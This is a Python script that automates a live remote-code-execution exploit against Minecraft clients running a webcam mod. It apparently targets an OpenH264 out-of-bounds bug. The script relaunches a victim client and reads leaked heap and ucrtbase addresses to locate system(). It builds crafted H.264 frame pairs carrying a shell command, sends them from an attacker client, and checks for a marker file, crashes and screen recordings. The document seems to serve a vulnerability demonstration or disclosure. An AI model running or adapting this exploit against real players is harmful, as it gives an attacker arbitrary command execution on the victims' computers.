"""Live RCE demo run: fresh victim per attempt, wc-spy oracle chooses the planable delta,
then pair_A/pair_B (gen4) go over the stock server while both Minecraft windows are recorded."""
import ctypes, ctypes.wintypes as wt, sys, os, time, glob, json, subprocess, hashlib, threading

D = '[REDACTED_PATH]/wc_live'
V = D + '/client-victim'
A = D + '/client-attacker'
HANDOFF = '[REDACTED_PATH]/scripts'
REPO = '[REDACTED_PATH]/webcam-fabric-openh264-oob'
BASE264 = '[REDACTED_PATH]/b256x64_base.264'
BASH = '[REDACTED_PATH]/bash.exe'
OUT = sys.argv[1] if len(sys.argv) > 1 else '[REDACTED_PATH]/rce_run'
CMD = sys.argv[2] if len(sys.argv) > 2 else 'cd>rce'
MARK = CMD.split('>')[-1]
MAXTRY = int(sys.argv[3]) if len(sys.argv) > 3 else 80
TMP_LOG = OUT + '/_sub.log'

sys.path.insert(0, HANDOFF)
sys.path.insert(0, REPO + '/live')
from delta_tool import parse_spy
import gen4

FR = OUT + '/frames'
os.makedirs(FR, exist_ok=True)
os.makedirs(OUT + '/pairs', exist_ok=True)


def sh(script, *args, timeout=180):
    with open(TMP_LOG, 'w') as f:
        r = subprocess.run([BASH, script] + list(args), stdin=subprocess.DEVNULL, stdout=f,
                           stderr=subprocess.STDOUT, timeout=timeout)
    return r.returncode, open(TMP_LOG, errors='replace').read()


def role_count(role):
    r = subprocess.run(['powershell', '-NoProfile', '-Command',
        "@(Get-CimInstance Win32_Process -Filter \"Name='java.exe'\" | Where-Object { $_.CommandLine -like '*client-%s*' -and $_.CommandLine -like '*KnotClient*' }).Count" % role],
        capture_output=True, text=True, timeout=60)
    return r.stdout.strip()


def role_pid(role):
    r = subprocess.run(['powershell', '-NoProfile', '-Command',
        "@(Get-CimInstance Win32_Process -Filter \"Name='java.exe'\" | Where-Object { $_.CommandLine -like '*client-%s*' -and $_.CommandLine -like '*KnotClient*' } | Select-Object -ExpandProperty ProcessId)" % role],
        capture_output=True, text=True, timeout=60)
    s = r.stdout.strip().split()
    return int(s[0]) if s else 0


def send_queue(lines):
    q = A + '/atk.queue.tmp'
    open(q, 'w').write('\n'.join(lines) + '\n')
    os.replace(q, A + '/atk.queue')
    for _ in range(200):
        if os.path.exists(A + '/atk.queue.done'):
            try:
                os.remove(A + '/atk.queue.done')
            except OSError:
                pass
            return True
        time.sleep(0.1)
    return False


def spy_now():
    fs = glob.glob(V + '/spy-*.log')
    if not fs:
        return None, None
    f = max(fs, key=os.path.getmtime)
    try:
        return f, parse_spy(f)
    except Exception:
        return f, None


def wait_pic(n, timeout=12):
    t0 = time.time()
    while time.time() - t0 < timeout:
        f, s = spy_now()
        if s and len(s['pics']) >= n:
            return f, s
        time.sleep(0.15)
    return spy_now()


def ucrtbase():
    fs = glob.glob(V + '/spy-*.log')
    if not fs:
        return 0x7ff87d250000
    s = open(max(fs, key=os.path.getmtime), errors='replace').read()
    for tok in s.split():
        if tok.startswith('ucrtbase='):
            v = tok.split('=')[1]
            if v and int(v, 16) > 0x10000:
                return int(v, 16)
    return 0x7ff87d250000


# ---------------- frame capture ----------------
u = ctypes.windll.user32
k = ctypes.windll.kernel32


class BIM(ctypes.Structure):
    _fields_ = [('biSize', wt.DWORD), ('biWidth', wt.LONG), ('biHeight', wt.LONG), ('biPlanes', wt.WORD),
                ('biBitCount', wt.WORD), ('biCompression', wt.DWORD), ('biSizeImage', wt.DWORD),
                ('biXPelsPerMeter', wt.LONG), ('biYPelsPerMeter', wt.LONG), ('biClrUsed', wt.DWORD),
                ('biClrImportant', wt.DWORD)]


def grab(h):
    from PIL import Image
    r = wt.RECT()
    if not h or not u.IsWindow(h) or not u.GetWindowRect(h, ctypes.byref(r)):
        return None
    w, hh = r.right - r.left, r.bottom - r.top
    if w <= 0 or hh <= 0:
        return None
    hdc = u.GetWindowDC(h)
    mdc = g_create(hdc)
    bmp = ctypes.windll.gdi32.CreateCompatibleBitmap(hdc, w, hh)
    ctypes.windll.gdi32.SelectObject(mdc, bmp)
    ok = u.PrintWindow(h, mdc, 2)
    bi = BIM(); bi.biSize = ctypes.sizeof(BIM); bi.biWidth = w; bi.biHeight = -hh
    bi.biPlanes = 1; bi.biBitCount = 32
    buf = ctypes.create_string_buffer(w * hh * 4)
    ctypes.windll.gdi32.GetDIBits(mdc, bmp, 0, hh, buf, ctypes.byref(bi), 0)
    img = Image.frombuffer('RGBA', (w, hh), buf, 'raw', 'BGRA', 0, 1).convert('RGB')
    ctypes.windll.gdi32.DeleteObject(bmp); g_del(mdc); u.ReleaseDC(h, hdc)
    return img if ok else None


g_create = ctypes.windll.gdi32.CreateCompatibleDC
g_del = ctypes.windll.gdi32.DeleteDC

EnumProc = ctypes.WINFUNCTYPE(ctypes.c_bool, wt.HWND, wt.LPARAM)


def find_mc(pid):
    out = []
    def cb(h, l):
        if u.IsWindowVisible(h):
            p = wt.DWORD(); u.GetWindowThreadProcessId(h, ctypes.byref(p))
            if p.value == pid:
                n = u.GetWindowTextLengthW(h); b = ctypes.create_unicode_buffer(n + 1); u.GetWindowTextW(h, b, n + 1)
                if 'Minecraft' in b.value:
                    out.append(h)
        return True
    u.EnumWindows(EnumProc(cb), 0)
    return out[0] if out else None


def alive(pid):
    h = k.OpenProcess(0x1000, False, pid)
    if not h:
        return False
    code = wt.DWORD()
    k.GetExitCodeProcess(h, ctypes.byref(code))
    k.CloseHandle(h)
    return code.value == 259


class Recorder:
    def __init__(self, vpid, apid, fps=15.0):
        self.vpid, self.apid, self.fps = vpid, apid, fps
        self.frames = []
        self.stop = False
        self.t0 = time.time()
        self.lock = threading.Lock()
        self.th = threading.Thread(target=self.loop, daemon=True)

    def start(self):
        self.th.start()

    def loop(self):
        n = 0
        while not self.stop:
            t = time.time() - self.t0
            hv = find_mc(self.vpid)
            ha = find_mc(self.apid)
            iv = grab(hv) if hv else None
            ia = grab(ha) if ha else None
            if iv is not None and iv.width >= 800:
                iv.save('%s/v_%04d.png' % (FR, n))
            else:
                iv = None
            if ia is not None and ia.width >= 800:
                ia.save('%s/a_%04d.png' % (FR, n))
            else:
                ia = None
            with self.lock:
                self.frames.append(dict(i=n, t=round(t, 3), v=iv is not None, a=ia is not None,
                                        vs=iv.size if iv is not None else None, asz=ia.size if ia is not None else None))
            n += 1
            time.sleep(max(0.0, 1.0 / self.fps - (time.time() - self.t0 - t)))

    def finish(self):
        self.stop = True
        self.th.join(timeout=2)
        return list(self.frames)


def main():
    log = open(OUT + '/run.log', 'a')

    def P(*a):
        s = ' '.join(str(x) for x in a)
        print(s, flush=True); log.write(s + '\n'); log.flush()

    for f in glob.glob(FR + '/*.png'):
        os.remove(f)
    P('START out=%s cmd=%s mark=%s max=%d' % (OUT, CMD, MARK, MAXTRY))
    for attempt in range(1, MAXTRY + 1):
        try:
            if os.path.exists(V + '/' + MARK):
                os.remove(V + '/' + MARK)
            for f in glob.glob(V + '/hs_err_pid*.log'):
                os.remove(f)
        except OSError:
            pass
        if role_count('attacker') == '0':
            rc, out = sh(HANDOFF + '/02_launch_client.sh', 'attacker')
            P('attacker relaunch', 'AUTH_OK attacker' in out)
            if 'AUTH_OK attacker' not in out:
                continue
        atk_off = sum(1 for _ in open(A + '/client.out.log', errors='replace'))
        rc, out = sh(HANDOFF + '/02_launch_client.sh', 'victim')
        if 'AUTH_OK victim' not in out:
            P('ATT', attempt, 'LAUNCH_FAIL', out.replace('\n', ' ')[-120:]); continue
        vpid = role_pid('victim')
        apid = role_pid('attacker')
        send_queue(['1 ' + BASE264 + ' 0'])
        f, s = wait_pic(1)
        if not s or not s['pics']:
            P('ATT', attempt, 'NO_PIC'); continue
        st = [x for x in s['states'] if 'ctx' in x]
        if not st:
            P('ATT', attempt, 'NO_CTX'); continue
        ctx = int(st[-1]['ctx'], 16)
        pic = s['pics'][-1]
        cur = pic['cur']
        bufs = {p['i']: p for p in pic['pics']}
        nxt = (1 - cur) if (1 - cur) in bufs else None
        deltas = {i: ctx - bufs[i]['pd0'] for i in bufs}
        choices = {i: gen4.choose(deltas[i]) for i in bufs}
        P('ATT %d ctx=%x cur=%d deltas=%s slots=%s' % (attempt, ctx, cur, deltas, {i: (c[0] if c else None) for i, c in choices.items()}))
        open(OUT + '/spy_base_%d.log' % attempt, 'w').write(open(f).read())
        target = None; extra = 0; seq = 2
        if nxt is not None and choices[nxt] is not None:
            target = nxt
        elif choices[cur] is not None:
            target = cur; extra = 1
        if target is None:
            continue
        if extra:
            send_queue(['%d %s 0' % (seq, BASE264)]); seq += 1
            f2, s2 = wait_pic(2, timeout=10)
            time.sleep(0.15)
            if not s2 or len(s2['pics']) < 2:
                P('  extra base not decoded'); continue
            pic2 = s2['pics'][-1]
            b2 = {p['i']: p for p in pic2['pics']}
            d2 = ctx - b2[target]['pd0']
            c2 = gen4.choose(d2)
            if c2 != choices[target]:
                P('  buffer moved after extra base, skip (%d -> %d)' % (deltas[target], d2)); continue
            P('  extra base decoded, cur=%d target buf=%d still %d' % (pic2['cur'], target, d2))
        delta = deltas[target]
        slot, pl = choices[target]
        ubase = ucrtbase()
        SYS = ubase + 0xdbae0
        pair = OUT + '/pairs/pair'
        rr = gen4.build(BASE264, delta, CMD, SYS, pair, slot=slot, Hmode='min', deblock=0, trigprefix=True, bvariant='full')
        P('  TARGET buf=%d delta=%d slot=%s plan=%s sys=%x ucrtbase=%x' % (target, delta, slot, pl, SYS, ubase))
        P('  GEN', rr)
        rec = Recorder(vpid, apid, fps=15.0)
        rec.start()
        time.sleep(1.4)
        events = []
        t_trig = time.time() - rec.t0
        events.append(('trigger', round(t_trig, 3)))
        send_queue(['%d %s_A.264 400' % (seq, pair), '%d %s_B.264 0' % (seq + 1, pair)])
        t_marker = None; t_crash = None; t_left = None
        t0 = time.time()
        while time.time() - t0 < 12.0:
            if t_marker is None and os.path.exists(V + '/' + MARK):
                t_marker = time.time() - rec.t0
                events.append(('marker', round(t_marker, 3)))
            if t_crash is None and not alive(vpid):
                t_crash = time.time() - rec.t0
                events.append(('crash', round(t_crash, 3)))
            if t_left is None:
                tail = open(A + '/client.out.log', errors='replace').read().splitlines()[atk_off:]
                if any('Victim left the game' in l for l in tail):
                    t_left = time.time() - rec.t0
                    events.append(('left', round(t_left, 3)))
            if t_crash is not None and time.time() - t0 > (t_crash + 2.6):
                break
            if t_marker is not None and t_crash is None and time.time() - t0 > 9.0:
                break
            if t_marker is None and time.time() - t0 > 5.0:
                break
            time.sleep(0.05)
        frames = rec.finish()
        meta = dict(events=events, frames=frames, cmd=CMD, marker=MARK, delta=delta, target_buf=target,
                    slot=slot, plan=pl, gen=rr, ctx=hex(ctx), pd0=hex(bufs[target]['pd0']),
                    pbuf0_pd0=-10272, sys_hex=hex(SYS), ucrtbase=hex(ubase), wp=ucrtbase(),
                    vpid=vpid, apid=apid)
        f3, s3 = spy_now()
        slot6_before = None; slot6_after = None
        if f3:
            lines = [l for l in open(f3, errors='replace') if l.startswith('SLOT ')]
            if lines:
                P('  SLOT first/last:', lines[0].strip()[:120], '|', lines[-1].strip()[:120])
            open(OUT + '/spy_after.log', 'w').write(open(f3).read())
            for l in lines:
                tok = [x for x in l.split() if x.startswith('slot6=')]
                if tok:
                    v = tok[0].split('=')[1]
                    slot6_before = slot6_before or v
                    slot6_after = v
        meta['slot6_before'] = slot6_before
        meta['slot6_after'] = slot6_after
        if t_marker is not None and os.path.exists(V + '/' + MARK):
            data = open(V + '/' + MARK, 'rb').read()
            meta['marker_bytes'] = len(data)
            meta['marker_content'] = data.decode('utf-8', 'replace')
            meta['marker_sha256'] = hashlib.sha256(data).hexdigest()
            open(OUT + '/marker.bin', 'wb').write(data)
            P('  MARKER', repr(data[:120]), 'bytes=%d' % len(data))
        hs = glob.glob(V + '/hs_err_pid*.log')
        meta['hs_err'] = [os.path.basename(x) for x in hs]
        if hs:
            open(OUT + '/hs_err.log', 'w').write(open(hs[0], errors='replace').read())
        json.dump(meta, open(OUT + '/meta.json', 'w'), indent=1)
        P('  RESULT marker=%s crash=%s left=%s frames=%d(%s..%s) hs=%s' % (
            t_marker is not None, t_crash is not None, t_left is not None, len(frames),
            min([x['t'] for x in frames if x['v']] or [0]), max([x['t'] for x in frames if x['v']] or [0]), meta['hs_err']))
        if t_marker is not None:
            open(OUT + '/SUCCESS.txt', 'a').write('attempt=%d delta=%d buf=%d slot=%s H=%d cmd=%s bytes=%d t=%d\n' % (
                attempt, delta, target, slot, pl['H'], CMD, meta.get('marker_bytes', 0), int(time.time())))
            P('SUCCESS')
            return
    P('FAILED')


if __name__ == '__main__':
    main()
